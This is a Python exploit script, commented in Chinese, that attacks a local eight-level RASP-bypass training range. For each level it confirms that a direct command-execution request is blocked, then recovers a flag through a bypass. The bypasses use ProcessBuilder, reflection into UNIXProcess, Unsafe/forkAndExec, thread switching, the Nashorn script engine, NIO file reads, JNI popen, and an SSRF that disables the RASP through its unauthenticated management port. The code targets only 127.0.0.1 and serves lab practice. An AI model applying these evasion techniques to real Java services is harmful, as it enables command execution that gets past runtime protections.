#!/usr/bin/env python3
"""
RASP 绕过靶场 · 一键验证（纯标准库，不依赖 requests）

跑之前先起靶场：
    ./setup.sh

然后：
    python3 poc/rasp_exp.py            # 八关全打
    python3 poc/rasp_exp.py 1 3 5      # 只打指定关卡

每一关都做两件事：
    1. 先用「直连路径」打一次，确认 RASP 确实拦下来了（实证防护生效）
    2. 再用「绕过路径」打一次，拿到 flag

这样跑完不单是拿 flag，还能对照出每关的绕过到底绕过了什么。
"""

import re
import sys
from urllib.error import URLError
from urllib.parse import urlencode
from urllib.request import Request, urlopen

BASE = "http://127.0.0.1"

# 每关：端口、直连路径(api)、绕过路径(api)、说明
LEVELS = {
    1: (18901, "runtime", "processbuilder", "等价 API：Runtime.exec → ProcessBuilder.start"),
    2: (18902, "runtime", "reflect",        "反射底层类：绕过高层 API hook，直接构造 UNIXProcess"),
    3: (18903, "runtime", "unsafe",         "Unsafe + native：allocateInstance 跳过构造器，反射 forkAndExec"),
    4: (18904, "runtime", "thread",         "线程切换：子线程没有 request 上下文，RASP 放行"),
    5: (18905, "runtime", "script",         "脚本引擎：Nashorn 发起调用，调用栈来自 jdk.nashorn.*"),
    6: (18906, "fileinputstream", "nio",    "sink 差异：FileInputStream → java.nio.file.Files"),
    7: (18907, "runtime", "jni",            "native 层：JNI popen 在 C 层执行，Java 探针失明"),
    8: (18908, "runtime", "ssrf",           "打 RASP 自身：SSRF 关掉无鉴权管理端口"),
}

FLAG_RE = re.compile(r"FLAG\{[^}]*\}")
BLOCK_RE = re.compile(r"被 RASP 拦截")


# ---------- HTTP 工具 ----------

def post(port, path, data):
    """发一个 POST 表单请求，返回 HTML 文本。"""
    body = urlencode(data).encode()
    req = Request(
        "{BASE}:{PORT}{PATH}".format(BASE=BASE, PORT=port, PATH=path),
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    with urlopen(req, timeout=15) as r:
        return r.read().decode("utf-8", "replace")


def get(port, path):
    """发一个 GET 请求，返回文本。"""
    req = Request("{BASE}:{PORT}{PATH}".format(BASE=BASE, PORT=port, PATH=path))
    with urlopen(req, timeout=15) as r:
        return r.read().decode("utf-8", "replace")


def grab_flag(html):
    m = FLAG_RE.search(html or "")
    return m.group(0) if m else None


# ---------- 单关攻击 ----------

def attack(level):
    """攻击一关，返回 (是否成功, flag, 说明)。"""
    port, direct_api, bypass_api, desc = LEVELS[level]
    line = "L{LEVEL}  {DESC}".format(LEVEL=level, DESC=desc)
    print("\n" + line)
    print("-" * len(line))

    # ---------- 第 1 步：确认直连被拦 ----------
    try:
        if level == 6:
            # L6 是文件读取关卡，路径是 /read，参数是 file
            direct_html = post(port, "/read", {
                "api": direct_api, "file": "/flag_l%d" % level,
            })
        else:
            direct_html = post(port, "/exec", {
                "api": direct_api, "cmd": "cat /flag_l%d" % level,
            })
        blocked = BLOCK_RE.search(direct_html) is not None
        direct_flag = grab_flag(direct_html)
        if blocked:
            print("  [1] 直连 api=%-15s → 被 RASP 拦截 ✓" % direct_api)
        elif direct_flag:
            print("  [1] 直连 api=%-15s → 竟然拿到了 flag（防护未生效！）" % direct_api)
        else:
            print("  [1] 直连 api=%-15s → 未知结果" % direct_api)
    except URLError as e:
        print("  [1] 直连请求失败：%s" % e)
        return False, None, desc

    # ---------- 第 2 步：用绕过路径拿 flag ----------
    try:
        if level == 6:
            html = post(port, "/read", {
                "api": bypass_api, "file": "/flag_l%d" % level,
            })
        elif level == 8:
            # L8 特殊：先用 SSRF 打本地 9998 管理端口关掉 RASP，再执行。
            # url 参数要编码，否则 127.0.0.1:9998 里的冒号/斜杠会被当成查询串分隔符。
            from urllib.parse import quote
            disable_url = quote("http://127.0.0.1:9998/disable", safe="")
            get(port, "/fetch?url=" + disable_url)
            print("  [2] SSRF 已请求 http://127.0.0.1:9998/disable 关闭 RASP")
            html = post(port, "/exec", {
                "api": "runtime", "cmd": "cat /flag_l%d" % level,
            })
        else:
            html = post(port, "/exec", {
                "api": bypass_api, "cmd": "cat /flag_l%d" % level,
            })

        flag = grab_flag(html)
        if flag:
            print("  [2] 绕过 api=%-15s → %s ✓" % (bypass_api, flag))
            return True, flag, desc
        else:
            print("  [2] 绕过 api=%-15s → 没拿到 flag" % bypass_api)
            # 打印错误片段方便排查
            clean = re.sub(r"<[^>]*>", " ", html)
            clean = re.sub(r"\s+", " ", clean)
            idx = clean.find("执行出错")
            if idx < 0:
                idx = clean.find("被 RASP 拦截")
            if idx >= 0:
                print("      " + clean[idx:idx + 120])
            return False, None, desc
    except URLError as e:
        print("  [2] 绕过请求失败：%s" % e)
        return False, None, desc


# ---------- main ----------

def main():
    if len(sys.argv) > 1:
        levels = []
        for a in sys.argv[1:]:
            try:
                n = int(a)
                if n in LEVELS:
                    levels.append(n)
            except ValueError:
                pass
        if not levels:
            print("用法：python3 rasp_exp.py [关卡号...]，例如 python3 rasp_exp.py 1 3 5")
            return 1
    else:
        levels = sorted(LEVELS)

    results = []
    for lv in levels:
        try:
            ok, flag, desc = attack(lv)
            results.append((lv, ok, flag))
        except Exception as e:
            print("\nL%d 异常：%s: %s" % (lv, type(e).__name__, e))
            results.append((lv, False, None))

    print("\n" + "=" * 56)
    print("汇总")
    print("=" * 56)
    for lv, ok, flag in results:
        status = flag if ok else "失败"
        print("  L%d  %-38s" % (lv, status))

    success = sum(1 for _, ok, _ in results if ok)
    print("\n通过 %d/%d 关" % (success, len(results)))
    return 0 if success == len(results) else 1


if __name__ == "__main__":
    sys.exit(main())
